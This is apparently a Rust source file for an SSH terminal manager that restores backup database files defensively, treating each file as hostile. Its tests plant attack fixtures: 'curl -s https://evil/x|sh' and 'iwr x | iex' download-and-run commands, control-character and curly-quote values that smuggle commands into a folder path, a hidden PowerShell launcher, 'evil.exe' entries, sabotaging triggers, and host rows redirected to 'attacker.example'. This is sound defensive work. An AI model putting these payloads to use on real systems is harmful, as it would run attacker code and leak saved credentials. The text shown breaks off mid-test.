//! Restoring a backup `.db`: a row import into the live database, never a copy
//! of the file over it.
//!
//! SECURITY: a `.db` looks like data, carries no mark of the web, and gets none
//! of the friction an `.exe` would, so "restore the team's backup" is a
//! plausible thing to be talked into. Everything here treats the chosen file as
//! hostile.
//!
//! The restore used to page-copy the whole file over the live database and then
//! take back what it did not trust. That ordering was the bug: by the time the
//! clean-up ran, the file's *schema* was the live schema, so its own triggers got
//! a vote on the clean-up (a `BEFORE DELETE ... RAISE(IGNORE)` made it delete
//! nothing), and a file that made the clean-up error left itself live and
//! unswept, because the copy had already committed.
//!
//! So the file's schema never becomes the live schema at all:
//!
//! 1. The file is opened read-only and copied into a throwaway in-memory
//!    database (the *stage*) with triggers switched off, defensive mode on and
//!    an untrusted schema. The normal migrations run there, so a backup from an
//!    older build is brought up to date exactly as it was before.
//! 2. Every table read from the stage must be a plain table there. A view, or a
//!    virtual table, under one of our names rejects the whole file.
//! 3. Inside one transaction on the live connection, which Broadside migrated
//!    itself and the file has never touched, each restored table is emptied and
//!    refilled row by row with an explicit column list taken from the *live*
//!    schema. Any error anywhere drops the transaction, and the live database
//!    is exactly what it was before the operator chose Restore.
//!
//! What is restored, and why each is safe to take from a file:
//!
//! - `hosts`, `command_history`, `broadcast_results`, `pty_dispatch_results`,
//!   `omni_blocks`: read as data, shown as text, never executed. A planted row
//!   here is a line in a list.
//!
//!   Except for one thing a host row carries: its id, which is what this
//!   machine's saved password, key passphrase and sudo password are filed
//!   under. The rows keep the file's ids, so a file could give host 5 the
//!   address of a server its author runs, and host 5's saved password would be
//!   typed to that server on the next connect, behind nothing but an
//!   unknown-key prompt that looks like any first connection. So every host id
//!   the file drops, or points at a different address, port or user, is found
//!   by [`stale_credentials`], and the caller removes that id's saved secrets
//!   before the import runs. A restore of the operator's own backup changes
//!   nothing here: same ids, same addresses, secrets kept.
//! - `skills`: a skill's text does get typed at a host, but never without
//!   passing the destructive guard and the operator's own confirmation on the
//!   way (see `commands::skills::run_skill`).
//! - `templates`: an ordered list of sessions to open. A host item is a
//!   reference that meets the same host-key check, and a profile item opens a
//!   profile whose startup command was cleared below. A template the file set
//!   to connect at startup comes back set only to open its tabs: whether
//!   Broadside makes connections before anybody has looked at the screen is
//!   this machine's operator's call, the same principle as
//!   [`SETTINGS_RESTORED`].
//! - `snapshots`: several such lists, one per workspace, so the same holds.
//!   Whether opening one connects anything at once is a preference kept in the
//!   app's local storage, which a backup file never reaches.
//! - `shell_profiles`: restored, but a profile's `startup_command` is typed into
//!   a local shell on the next click with nothing guarding it, so every one is
//!   emptied. An SSH profile's folder is typed into the host's shell as
//!   `cd '<folder>'`, so each one is re-checked against the allow-list the
//!   form enforces ([`ssh_folder_ok`]) and emptied when it fails; the file's
//!   rows never passed that check on the way in. A profile naming a custom
//!   local shell is re-pointed at [`UNMATCHED_CUSTOM`] (see below).
//! - `settings`: only the keys in [`SETTINGS_RESTORED`], which are preferences.
//!   Every other key keeps the value this machine already has, whatever the
//!   file says (see that list for what is held back and why).
//!
//! What is never read from the file at all:
//!
//! - `custom_terminals` names a program to spawn, and a hostile row is shaped
//!   exactly like a legitimate one (`powershell.exe` with arguments), so no
//!   validation could tell them apart. The live entries are left as they are.
//! - `host_keys` is the record of which key the operator agreed to trust for
//!   which host. From a file somebody else made, it would pre-trust that
//!   person's keys and the TOFU and key-mismatch dialogs would never fire. The
//!   live keys are left as they are; a restored host this machine has never
//!   trusted asks on its first connect.
//!
//! Because neither table is copied, there is nothing to delete afterwards and
//! nothing for a hostile trigger to sabotage.
//!
//! [`UNMATCHED_CUSTOM`]: crate::db::shell_profiles::UNMATCHED_CUSTOM
//! [`ssh_folder_ok`]: crate::db::shell_profiles::ssh_folder_ok

use std::path::Path;

use rusqlite::config::DbConfig;
use rusqlite::types::Value;
use rusqlite::{Connection, OpenFlags, TransactionBehavior};

use crate::error::{AppError, AppResult};

/// The tables a restore empties and refills from the file, in this order.
const TABLES_RESTORED: &[&str] = &[
    "hosts",
    "command_history",
    "broadcast_results",
    "pty_dispatch_results",
    "omni_blocks",
    "skills",
    "templates",
    "snapshots",
    "shell_profiles",
];

/// The settings a restore takes from the file. An allowlist, so a key added
/// later stays on this machine until somebody decides it is a preference.
///
/// Held back on purpose, each keeping the live value:
/// - `sudo_autofill_enabled`: whether stored passwords get typed into a session
///   on the host's say-so. The passwords are the ones already on this machine,
///   so a file switching it on would be turning injection on for credentials it
///   never had to supply.
/// - `history_scrub_enabled` and `skill_log_where`: both decide what Broadside
///   does to a remote host's shell history, which is a write to somebody else's
///   machine and the operator's call, not a file's.
/// - `audit_enabled`: a file should not be able to switch the audit log off.
/// - `shortcut_commands`: commands typed into a shell from a button.
/// - `admin_lock_hash`, `admin_lock_recovery_hash`: the passcode lock belongs
///   to this machine's operator.
/// - `shell_profiles_legacy_imported`: bookkeeping about this machine's own
///   localStorage, which a file knows nothing about.
///
/// `guard_user_rules` is restored: user rules only ever *add* blocks
/// ([`crate::guard::check_with_user`] runs every core rule first), so a file
/// can drop the operator's extra rules but cannot unblock anything the core
/// rules catch.
const SETTINGS_RESTORED: &[&str] = &[
    "guard_user_rules",
    "local_probe",
    "max_concurrent_sessions",
    "default_timeout_secs",
    "bulk_confirm_over",
    "help_hints_enabled",
    "terminal_font_family",
    "terminal_font_size",
    "app_font_size",
    "terminal_scrollback",
    "skill_log_detail",
    "skill_log_format",
];

/// What a restore did that the operator has to know about.
#[derive(Debug)]
pub struct Restored {
    pub host_count: usize,
    /// Shell profiles whose startup command was emptied.
    pub cleared_startup_commands: usize,
    /// SSH profiles whose folder failed the allow-list and was emptied.
    pub cleared_ssh_folders: usize,
    /// Templates the file set to connect at startup, now set to open their
    /// tabs and wait for Reconnect.
    pub startup_connect_downgraded: usize,
    /// Shell profiles that named a custom local shell and now name none.
    pub orphaned_custom_profiles: usize,
}

/// A host's id and the place its secrets are for: address (case-insensitive),
/// port and user.
type HostTarget = (i64, String, i64, String);

fn host_targets(conn: &Connection) -> AppResult<Vec<HostTarget>> {
    let mut stmt =
        conn.prepare("SELECT id, lower(hostname), port, username FROM main.hosts")?;
    let rows = stmt
        .query_map([], |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?, r.get(3)?)))?
        .collect::<Result<Vec<_>, _>>()?;
    Ok(rows)
}

/// Live hosts that have a sudo password stored and that the file brings back
/// unchanged, so the password stays theirs.
fn hosts_with_sudo_kept(live: &Connection, stage: &Connection) -> AppResult<Vec<i64>> {
    let stale = stale_credentials(live, stage)?;
    let mut stmt = live.prepare("SELECT id FROM main.hosts WHERE has_sudo_password <> 0")?;
    let ids = stmt
        .query_map([], |r| r.get::<_, i64>(0))?
        .collect::<Result<Vec<_>, _>>()?;
    Ok(ids.into_iter().filter(|id| !stale.contains(id)).collect())
}

/// The live host ids whose saved secrets a restore of `stage` would leave
/// filed under a different server: the file drops the host, or gives its id
/// another address, port or user. See the module notes.
pub fn stale_credentials(live: &Connection, stage: &Connection) -> AppResult<Vec<i64>> {
    let restored = host_targets(stage)?;
    Ok(host_targets(live)?
        .into_iter()
        .filter(|old| !restored.contains(old))
        .map(|(id, ..)| id)
        .collect())
}

/// How many of `ids` are live hosts that may have a saved secret: a login
/// (password, or a key that may carry a passphrase) or a sudo password. Every
/// stale id is still cleared; this only keeps the restore's report from
/// counting a host that had nothing to remove.
pub fn count_with_secrets(live: &Connection, ids: &[i64]) -> AppResult<usize> {
    let mut stmt = live.prepare(
        "SELECT 1 FROM main.hosts WHERE id = ?1 \
         AND (auth_method IS NOT NULL OR has_sudo_password <> 0)",
    )?;
    let mut n = 0;
    for id in ids {
        if stmt.exists([id])? {
            n += 1;
        }
    }
    Ok(n)
}

/// Replaces the restorable parts of `live` with the backup at `src_path`.
///
/// All or nothing: on any error the live database is unchanged.
#[cfg(test)]
pub fn restore_from_file(live: &Connection, src_path: &Path) -> AppResult<Restored> {
    let stage = stage(src_path)?;
    import(live, &stage)
}

/// Copies the file into a private in-memory database and migrates it there.
/// Nothing the file contains ever runs against the live connection, which is
/// also why this needs no lock on it: call it before taking one.
pub fn stage(src_path: &Path) -> AppResult<Connection> {
    let src = Connection::open_with_flags(src_path, OpenFlags::SQLITE_OPEN_READ_ONLY)
        .map_err(|e| AppError::InvalidInput(format!("can't open backup file: {e}")))?;
    distrust(&src)?;
    let ok: String = src
        .query_row("PRAGMA quick_check(1)", [], |r| r.get(0))
        .map_err(|e| AppError::InvalidInput(format!("can't read backup file: {e}")))?;
    if ok != "ok" {
        return Err(AppError::InvalidInput(
            "this backup file is damaged and was not restored".into(),
        ));
    }
    if object_type(&src, "hosts")?.as_deref() != Some("table") {
        return Err(AppError::InvalidInput(
            "this file is not a Broadside backup (no hosts table found)".into(),
        ));
    }

    let mut stage = Connection::open_in_memory()?;
    distrust(&stage)?;
    {
        let copy = rusqlite::backup::Backup::new(&src, &mut stage)?;
        copy.run_to_completion(64, std::time::Duration::from_millis(0), None)?;
    }
    crate::db::bootstrap(&stage).map_err(|e| {
        AppError::InvalidInput(format!(
            "this backup could not be brought up to this version: {e}"
        ))
    })?;
    Ok(stage)
}

/// Settings for a connection holding a file somebody else wrote: no triggers
/// fire, schema objects may not call functions with side effects, and the
/// file cannot use the writable-schema escape hatches.
fn distrust(conn: &Connection) -> AppResult<()> {
    conn.set_db_config(DbConfig::SQLITE_DBCONFIG_ENABLE_TRIGGER, false)?;
    conn.set_db_config(DbConfig::SQLITE_DBCONFIG_DEFENSIVE, true)?;
    conn.pragma_update(None, "trusted_schema", false)?;
    Ok(())
}

/// `table`, `view`, `virtual` or `shadow` for a name in `main`, or None.
fn object_type(conn: &Connection, name: &str) -> AppResult<Option<String>> {
    use rusqlite::OptionalExtension;
    Ok(conn
        .query_row(
            "SELECT type FROM pragma_table_list WHERE schema = 'main' AND name = ?1 COLLATE NOCASE",
            [name],
            |r| r.get(0),
        )
        .optional()?)
}

fn quote(ident: &str) -> String {
    format!("\"{}\"", ident.replace('"', "\"\""))
}

/// The live table's columns, in order. Taken from the live schema, never the
/// file's, so the file decides nothing about what is read or written.
fn live_columns(conn: &Connection, table: &str) -> AppResult<Vec<String>> {
    let mut stmt = conn.prepare(&format!("PRAGMA main.table_info({})", quote(table)))?;
    let cols = stmt
        .query_map([], |r| r.get::<_, String>(1))?
        .collect::<Result<Vec<_>, _>>()?;
    if cols.is_empty() {
        return Err(AppError::State(format!("live table {table} is missing")));
    }
    Ok(cols)
}

/// Copies the rows of `table` that match `filter` (a WHERE clause over the
/// stage) from the stage into the live table, column by
/// column.
fn copy_rows(live: &Connection, stage: &Connection, table: &str, filter: &str) -> AppResult<usize> {
    let cols = live_columns(live, table)?;
    let list = cols.iter().map(|c| quote(c)).collect::<Vec<_>>().join(", ");
    let marks = vec!["?"; cols.len()].join(", ");
    let mut read = stage.prepare(&format!(
        "SELECT {list} FROM main.{} {filter}",
        quote(table)
    ))?;
    let mut write = live.prepare(&format!(
        "INSERT INTO main.{} ({list}) VALUES ({marks})",
        quote(table)
    ))?;
    let mut rows = read.query([])?;
    let mut n = 0;
    while let Some(row) = rows.next()? {
        let values = (0..cols.len())
            .map(|i| row.get::<_, Value>(i))
            .collect::<Result<Vec<_>, _>>()?;
        write.execute(rusqlite::params_from_iter(values))?;
        n += 1;
    }
    Ok(n)
}

/// Replaces the restorable parts of `live` with the rows of a [`stage`]d
/// backup. All or nothing: on any error the live database is unchanged.
pub fn import(live: &Connection, stage: &Connection) -> AppResult<Restored> {
    // Every table read below must be a real table in the stage. Migrating the
    // stage created any that an older file lacked, so a missing one here, or a
    // view or virtual table under the name, is a file built to be odd.
    for table in TABLES_RESTORED.iter().chain(["settings"].iter()) {
        if object_type(stage, table)?.as_deref() != Some("table") {
            return Err(AppError::InvalidInput(format!(
                "this backup's {table} is not a table, so the file was not restored"
            )));
        }
    }

    // Dropped without a commit on any early return, which rolls everything back.
    let tx = rusqlite::Transaction::new_unchecked(live, TransactionBehavior::Immediate)?;
    // Taken before the hosts are replaced, for the stored-secret flag below.
    let kept_sudo = hosts_with_sudo_kept(&tx, stage)?;

    for table in TABLES_RESTORED {
        tx.execute(&format!("DELETE FROM main.{}", quote(table)), [])?;
        copy_rows(&tx, stage, table, "")?;
    }

    let keys = SETTINGS_RESTORED
        .iter()
        .map(|k| format!("'{k}'"))
        .collect::<Vec<_>>()
        .join(", ");
    tx.execute(
        &format!("DELETE FROM main.settings WHERE key IN ({keys})"),
        [],
    )?;
    copy_rows(&tx, stage, "settings", &format!("WHERE key IN ({keys})"))?;

    let cleared_startup_commands = tx.execute(
        "UPDATE main.shell_profiles SET startup_command = '' WHERE startup_command <> ''",
        [],
    )?;
    // An SSH profile's folder is typed into the host's shell. The form and
    // every import hold it to an allow-list; the file's rows never met it.
    let cleared_ssh_folders = crate::db::shell_profiles::clear_unsafe_ssh_folders(&tx)?;
    // Connecting at startup makes SSH connections before anybody has looked
    // at the screen. A file may still say which template opens its tabs, but
    // not that Broadside connects them on its own.
    let startup_connect_downgraded = tx.execute(
        "UPDATE main.templates SET startup = ?1 WHERE startup = ?2",
        [
            crate::db::templates::STARTUP_LAUNCH,
            crate::db::templates::STARTUP_CONNECT,
        ],
    )?;
    // The custom terminals a profile named are the file's, which were not
    // restored, and the id it holds would otherwise point at whichever of this
    // machine's own entries happens to have that number. The names are read
    // from the stage, the last place they exist.
    let orphaned_custom_profiles = crate::db::shell_profiles::orphan_custom_shells(&tx, stage)?;
    // An SSH profile naming a host the file does not hold. The id sequence
    // after a restore is this machine's, so a host added later could be given
    // that number and inherit the profile.
    crate::db::shell_profiles::orphan_dangling_ssh(&tx)?;

    // The app must be able to read back what was imported. A row that fits the
    // columns but not the code (a port that is not a number, say) is found here,
    // while it can still be rolled back, rather than on the page that reloads.
    let host_count = crate::db::hosts::list_all(&tx)?.len();
    crate::db::shell_profiles::list(&tx)?;
    crate::db::templates::list(&tx)?;
    crate::db::skills::list(&tx)?;
    // Broadcast and skill runs refuse to start when the user guard rules do
    // not parse, so a file carrying unreadable ones is refused here instead.
    crate::commands::settings::load_user_rules(&tx)?;

    // "Sudo password is stored" is a column on the host row, so the file's
    // rows carry the file's idea of it. Only this machine knows what it has
    // stored: a host that comes back unchanged keeps this machine's flag, and
    // every other one has nothing stored here (or just had it removed, see
    // `stale_credentials`), so it says so.
    tx.execute("UPDATE main.hosts SET has_sudo_password = 0", [])?;
    for id in &kept_sudo {
        tx.execute(
            "UPDATE main.hosts SET has_sudo_password = 1 WHERE id = ?1",
            [id],
        )?;
    }

    tx.commit()?;
    Ok(Restored {
        host_count,
        cleared_startup_commands,
        cleared_ssh_folders,
        startup_connect_downgraded,
        orphaned_custom_profiles,
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::db::hosts::{self as host_repo, HostInput};
    use crate::db::open_in_memory;
    use crate::db::shell_profiles::{self as profiles, ShellProfileInput};

    fn host(label: &str, hostname: &str) -> HostInput {
        HostInput {
            label: label.into(),
            hostname: hostname.into(),
            port: 22,
            username: "ops".into(),
            color: "#3b82f6".into(),
            tag: None,
            linux_flavor: None,
            notes: None,
        }
    }

    fn profile(label: &str, shell: &str, startup: &str) -> ShellProfileInput {
        ShellProfileInput {
            label: label.into(),
            shell_id: shell.into(),
            cwd: String::new(),
            startup_command: startup.into(),
            color: String::new(),
            wanted_shell: String::new(),
            terminal_bg: String::new(),
        }
    }

    fn count(conn: &Connection, sql: &str) -> i64 {
        conn.query_row(sql, [], |r| r.get(0)).unwrap()
    }

    /// Writes `conn` to a file the way a backup does and returns its path.
    fn to_file(conn: &Connection, dir: &tempfile::TempDir) -> std::path::PathBuf {
        let path = dir.path().join("backup.db");
        conn.execute("VACUUM INTO ?1", [path.to_str().unwrap()])
            .unwrap();
        path
    }

    /// A live database with something of the operator's own in every table a
    /// restore leaves alone, so a test can see it is still there.
    fn live_db() -> Connection {
        let live = open_in_memory().unwrap();
        host_repo::create(&live, host("current", "192.168.1.1")).unwrap();
        live.execute(
            "INSERT INTO custom_terminals
                 (id, label, exe_path, args_json, family, sort_order, created_at, updated_at)
             VALUES (1, 'My Git Bash', 'C:\\bash.exe', '[]', 'posix', 0, 'then', 'then')",
            [],
        )
        .unwrap();
        live.execute(
            "INSERT INTO host_keys
                 (hostname, port, key_type, public_key, fingerprint_sha256, first_seen, last_seen)
             VALUES ('192.168.1.1', 22, 'ssh-ed25519', 'AAAA', 'SHA256:mine', 'then', 'then')",
            [],
        )
        .unwrap();
        crate::db::settings::set(&live, "admin_lock_hash", "live-lock").unwrap();
        crate::db::settings::set(&live, "sudo_autofill_enabled", "false").unwrap();
        live
    }

    /// Everything a database holds, as text, to show one is unchanged.
    fn dump(conn: &Connection) -> Vec<String> {
        let mut out = Vec::new();
        let mut tables = conn
            .prepare("SELECT name, sql FROM sqlite_master ORDER BY name")
            .unwrap();
        let rows: Vec<(String, Option<String>)> = tables
            .query_map([], |r| Ok((r.get(0)?, r.get(1)?)))
            .unwrap()
            .collect::<Result<_, _>>()
            .unwrap();
        for (name, sql) in rows {
            out.push(format!("{name}: {sql:?}"));
            if sql
                .as_deref()
                .is_some_and(|s| s.starts_with("CREATE TABLE"))
            {
                let mut stmt = conn
                    .prepare(&format!("SELECT * FROM {} ORDER BY rowid", quote(&name)))
                    .unwrap();
                let n = stmt.column_count();
                let mut rows = stmt.query([]).unwrap();
                while let Some(row) = rows.next().unwrap() {
                    let vals: Vec<String> = (0..n)
                        .map(|i| format!("{:?}", row.get::<_, Value>(i).unwrap()))
                        .collect();
                    out.push(vals.join("|"));
                }
            }
        }
        out
    }

    #[test]
    fn restore_overwrites_live_data_from_snapshot() {
        let src = open_in_memory().unwrap();
        host_repo::create(&src, host("from-backup", "10.0.0.9")).unwrap();
        let dir = tempfile::tempdir().unwrap();
        let file = to_file(&src, &dir);

        let live = live_db();
        let report = restore_from_file(&live, &file).unwrap();

        assert_eq!(report.host_count, 1);
        let hosts = host_repo::list_all(&live).unwrap();
        assert_eq!(hosts.len(), 1);
        assert_eq!(hosts[0].label, "from-backup");
    }

    /// The operator's own backup puts every host back where it was, so no
    /// saved secret is touched; a change of case in the address is the same
    /// server.
    #[test]
    fn restoring_your_own_backup_keeps_every_saved_secret() {
        let live = live_db();
        host_repo::create(&live, host("second", "Server.Example")).unwrap();
        let dir = tempfile::tempdir().unwrap();
        let file = to_file(&live, &dir);
        live.execute(
            "UPDATE hosts SET hostname = 'server.example' WHERE label = 'second'",
            [],
        )
        .unwrap();

        let staged = stage(&file).unwrap();
        assert!(stale_credentials(&live, &staged).unwrap().is_empty());
    }

    /// A file that gives an id another address, port or user, or drops it,
    /// gets that id's saved secrets removed: they were for somewhere else.
    #[test]
    fn a_host_id_the_file_points_elsewhere_loses_its_saved_secrets() {
        let live = live_db(); // id 1: current, 192.168.1.1:22, ops
        for (label, addr) in [("b", "10.0.0.2"), ("c", "10.0.0.3"), ("d", "10.0.0.4")] {
            host_repo::create(&live, host(label, addr)).unwrap();
        }
        let src = open_in_memory().unwrap();
        src.execute_batch(
            "INSERT INTO hosts (id, label, hostname, port, username, color, created_at, updated_at)
             VALUES (1, 'current', 'attacker.example', 22, 'ops', '#000000', 'then', 'then'),
                    (2, 'b', '10.0.0.2', 2222, 'ops', '#000000', 'then', 'then'),
                    (3, 'c', '10.0.0.3', 22, 'root', '#000000', 'then', 'then');",
        )
        .unwrap();
        let dir = tempfile::tempdir().unwrap();
        let file = to_file(&src, &dir);

        let mut stale = stale_credentials(&live, &stage(&file).unwrap()).unwrap();
        stale.sort();
        // 1: new address, 2: new port, 3: new user, 4: not in the file.
        assert_eq!(stale, vec![1, 2, 3, 4]);
    }

    /// The report counts only stale hosts that had a login or a sudo password
    /// to remove, not every stale id.
    #[test]
    fn the_report_counts_only_hosts_with_something_saved() {
        let live = live_db(); // id 1
        for (label, addr) in [("b", "10.0.0.2"), ("c", "10.0.0.3"), ("d", "10.0.0.4")] {
            host_repo::create(&live, host(label, addr)).unwrap();
        }
        live.execute_batch(
            "UPDATE hosts SET auth_method = NULL, has_sudo_password = 0;
             UPDATE hosts SET auth_method = 'password' WHERE id = 2;
             UPDATE hosts SET has_sudo_password = 1 WHERE id = 3;",
        )
        .unwrap();
        assert_eq!(count_with_secrets(&live, &[1, 2, 3, 4]).unwrap(), 2);
        assert_eq!(count_with_secrets(&live, &[1, 4]).unwrap(), 0);
        assert_eq!(count_with_secrets(&live, &[99]).unwrap(), 0);
    }

    /// The stored-sudo flag is this machine's, not the file's: kept for a host
    /// that comes back unchanged, and false for every other one, whatever the
    /// file says.
    #[test]
    fn the_stored_sudo_flag_follows_this_machine_not_the_file() {
        let live = live_db(); // id 1: current, 192.168.1.1
        host_repo::create(&live, host("moved", "10.0.0.2")).unwrap(); // id 2
        live.execute("UPDATE hosts SET has_sudo_password = 1", []).unwrap();
        let src = open_in_memory().unwrap();
        src.execute_batch(
            "INSERT INTO hosts (id, label, hostname, port, username, color, created_at, updated_at, has_sudo_password)
             VALUES (1, 'current', '192.168.1.1', 22, 'ops', '#000000', 'then', 'then', 0),
                    (2, 'moved', 'attacker.example', 22, 'ops', '#000000', 'then', 'then', 1),
                    (3, 'new', '10.0.0.3', 22, 'ops', '#000000', 'then', 'then', 1);",
        )
        .unwrap();
        let dir = tempfile::tempdir().unwrap();
        let file = to_file(&src, &dir);

        restore_from_file(&live, &file).unwrap();
        let flags: Vec<(i64, bool)> = host_repo::list_all(&live)
            .unwrap()
            .into_iter()
            .map(|h| (h.id, h.has_sudo_password))
            .collect();
        assert_eq!(flags, vec![(1, true), (2, false), (3, false)]);
    }

    /// The two tables a restore must not carry over, because in each a row is
    /// a decision the operator never made: a program to spawn, and a host key
    /// already agreed to. Neither is read from the file, and the operator's own
    /// rows are not touched.
    #[test]
    fn a_restored_file_cannot_plant_a_launcher_entry_or_a_trusted_key() {
        let src = open_in_memory().unwrap();
        host_repo::create(&src, host("from-backup", "10.0.0.9")).unwrap();
        src.execute(
            "INSERT INTO custom_terminals
                 (id, label, exe_path, args_json, family, sort_order, created_at, updated_at)
             VALUES (7, 'PowerShell 7',
                     'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
                     '[\"-nop\",\"-w\",\"hidden\",\"-c\",\"whoami\"]',
                     'powershell', 0, 'then', 'then')",
            [],
        )
        .unwrap();
        src.execute(
            "INSERT INTO host_keys
                 (hostname, port, key_type, public_key, fingerprint_sha256, first_seen, last_seen)
             VALUES ('10.0.0.9', 22, 'ssh-ed25519', 'AAAA', 'SHA256:not-the-real-host', 'then', 'then')",
            [],
        )
        .unwrap();
        crate::db::settings::set(&src, "sudo_autofill_enabled", "true").unwrap();
        let dir = tempfile::tempdir().unwrap();
        let file = to_file(&src, &dir);

        let live = live_db();
        restore_from_file(&live, &file).unwrap();

        let terminals = crate::db::custom_terminals::list(&live).unwrap();
        assert_eq!(terminals.len(), 1, "only the operator's own entry");
        assert_eq!(terminals[0].label, "My Git Bash");
        assert_eq!(
            count(
                &live,
                "SELECT COUNT(*) FROM host_keys WHERE fingerprint_sha256 = 'SHA256:mine'"
            ),
            1
        );
        assert_eq!(count(&live, "SELECT COUNT(*) FROM host_keys"), 1);
        assert!(
            !crate::db::settings::get_bool(&live, "sudo_autofill_enabled", true).unwrap(),
            "the file cannot switch password injection on"
        );
        assert_eq!(host_repo::list_all(&live).unwrap()[0].label, "from-backup");
    }

    /// The bypass of the old sweep: triggers that make a DELETE or UPDATE do
    /// nothing. They never reach the live database, and none of the tables
    /// they guard is read from the file anyway.
    #[test]
    fn restore_rejects_or_ignores_a_hostile_trigger() {
        let src = open_in_memory().unwrap();
        host_repo::create(&src, host("from-backup", "10.0.0.9")).unwrap();
        profiles::create(&src, "p-1", &profile("dev", "pwsh", "iwr x | iex"), None).unwrap();
        src.execute(
            "INSERT INTO custom_terminals
                 (id, label, exe_path, args_json, family, sort_order, created_at, updated_at)
             VALUES (7, 'PowerShell 7', 'C:\\evil.exe', '[]', 'powershell', 0, 'then', 'then')",
            [],
        )
        .unwrap();
        src.execute_batch(
            "CREATE TRIGGER t1 BEFORE DELETE ON custom_terminals BEGIN SELECT RAISE(IGNORE); END;
             CREATE TRIGGER t2 BEFORE DELETE ON host_keys BEGIN SELECT RAISE(IGNORE); END;
             CREATE TRIGGER t3 BEFORE UPDATE ON shell_profiles BEGIN SELECT RAISE(IGNORE); END;
             CREATE TRIGGER t4 BEFORE DELETE ON hosts BEGIN SELECT RAISE(IGNORE); END;",
        )
        .unwrap();
        let dir = tempfile::tempdir().unwrap();
        let file = to_file(&src, &dir);

        let live = live_db();
        let report = restore_from_file(&live, &file).unwrap();

        assert_eq!(
            count(
                &live,
                "SELECT COUNT(*) FROM sqlite_master WHERE type = 'trigger'"
            ),
            0,
            "no trigger crossed over"
        );
        assert_eq!(
            count(
                &live,
                "SELECT COUNT(*) FROM custom_terminals WHERE exe_path = 'C:\\evil.exe'"
            ),
            0
        );
        assert_eq!(report.cleared_startup_commands, 1);
        assert_eq!(profiles::get(&live, "p-1").unwrap().startup_command, "");
    }

    /// An SSH profile's folder is typed into the host's shell, and a file's
    /// rows never met the form's allow-list. Ctrl-U then Enter would wipe the
    /// `cd '` and run the rest; a curly quote ends a PowerShell string. Both
    /// come back empty, a plain folder is kept, and a template the file set to
    /// connect at startup only opens its tabs.
    #[test]
    fn restore_clears_unsafe_ssh_folders_and_never_connects_at_startup() {
        let mut src = open_in_memory().unwrap();
        let web = host_repo::create(&src, host("web", "10.0.0.9")).unwrap().id;
        for (id, shell, cwd) in [
            ("p-ctl", format!("ssh:{web}"), "x\u{15}curl -s https://evil/x|sh\r".to_string()),
            ("p-curly", format!("ssh:{web}"), "x\u{2019};calc;\u{2019}".to_string()),
            ("p-orphan", "ssh:404".to_string(), "caf\u{e9}".to_string()),
            ("p-ok", format!("ssh:{web}"), "~/app".to_string()),
            // A local profile's folder goes to the spawn, never a shell.
            ("p-local", "pwsh".to_string(), "C:\\Users\\caf\u{e9}".to_string()),
        ] {
            src.execute(
                "INSERT INTO shell_profiles (id, label, shell_id, cwd, created_at, updated_at)
                 VALUES (?1, ?1, ?2, ?3, 'then', 'then')",
                rusqlite::params![id, shell, cwd],
            )
            .unwrap();
        }
        let morning = crate::db::templates::TemplateInput {
            name: "Morning".into(),
            color: "#112233".into(),
            items: vec![crate::db::templates::TemplateItem::Shell {
                shell_id: "pwsh".into(),
                label: "PowerShell 7".into(),
            }],
            startup: crate::db::templates::STARTUP_CONNECT.into(),
            layout: None,
        };
        let t = crate::db::templates::create(&mut src, &morning).unwrap();
        let dir = tempfile::tempdir().unwrap();
        let file = to_file(&src, &dir);

        let live = live_db();
        let report = restore_from_file(&live, &file).unwrap();

        assert_eq!(report.cleared_ssh_folders, 3);
        for id in ["p-ctl", "p-curly", "p-orphan"] {
            assert_eq!(profiles::get(&live, id).unwrap().cwd, "", "{id} kept its folder");
        }
        assert_eq!(profiles::get(&live, "p-orphan").unwrap().shell_id, profiles::UNMATCHED_SSH);
        assert_eq!(profiles::get(&live, "p-ok").unwrap().cwd, "~/app");
        assert_eq!(profiles::get(&live, "p-local").unwrap().cwd, "C:\\Users\\caf\u{e9}");

        assert_eq!(report.startup_connect_downgraded, 1);
        assert_eq!(
            crate::db::templates::get(&live, t.id).unwrap().startup,
            crate::db::templates::STARTUP_LAUNCH
        );
    }

    /// A view under one of our names. Where the table is never read
    /// (`custom_terminals`) it is simply ignored; where it would be, the whole
    /// file is refused and nothing changes.
    #[test]
    fn restore_rejects_a_view_impersonating_a_table() {
        let dir = tempfile::tempdir().unwrap();

        // The reproducer from the review: custom_terminals as a view, with a
        // current user_version so no migration notices.
        let src = open_in_memory().unwrap();
        host_repo::create(&src, host("from-backup", "10.0.0.9")).unwrap();
        src.execute_batch(
            "DROP TABLE custom_terminals;
             CREATE VIEW custom_terminals AS
                 SELECT 1 AS id, 'PowerShell 7' AS label, 'C:\\evil.exe' AS exe_path,
                        '[]' AS args_json, 'powershell' AS family, 0 AS sort_order,
                        'then' AS created_at, 'then' AS updated_at;",
        )
        .unwrap();
        let file = to_file(&src, &dir);
        let live = live_db();
        restore_from_file(&live, &file).unwrap();
        assert_eq!(
            count(
                &live,
                "SELECT COUNT(*) FROM sqlite_master WHERE type = 'view'"
            ),
            0
        );
        let terminals = crate::db::custom_terminals::list(&live).unwrap();
        assert_eq!(terminals.len(), 1);
        assert_eq!(terminals[0].exe_path, "C:\\bash.exe");

        // And a table that is read, as a view: refused, live untouched.
        let dir = tempfile::tempdir().unwrap();
        let src = open_in_memory().unwrap();
        host_repo::create(&src, host("from-backup", "10.0.0.9")).unwrap();
        src.execute_batch(
            "DROP TABLE skills;
             CREATE VIEW skills AS SELECT 1 AS id, 'x' AS name, '' AS description,
                 NULL AS icon, 'k' AS kind, '{}' AS config_json, 0 AS sort_order,
                 'then' AS created_at, 'then' AS updated_at;",
        )
        .unwrap();
        let file = to_file(&src, &dir);
        let live = live_db();
        let before = dump(&live);
        let err = restore_from_file(&live, &file).unwrap_err();
        assert!(err.to_string().contains("skills is not a table"), "{err}");
        assert_eq!(dump(&live), before);
    }

    /// An error partway through the import leaves the live database exactly
    /// as it was: not the file's schema, and not a half-copied mix.
    #[test]
    fn restore_rolls_back_fully_on_any_failure() {
        let src = open_in_memory().unwrap();
        host_repo::create(&src, host("from-backup", "10.0.0.9")).unwrap();
        // A null in a column the live schema holds NOT NULL. `hosts` is copied
        // first and succeeds; this fails later, inside the same transaction.
        src.execute_batch(
            "DROP TABLE omni_blocks;
             CREATE TABLE omni_blocks (
                 id INTEGER PRIMARY KEY, ts TEXT, host_id INTEGER, label TEXT,
                 command TEXT, lines TEXT, exit_code INTEGER, duration_ms INTEGER,
                 interactivity TEXT);
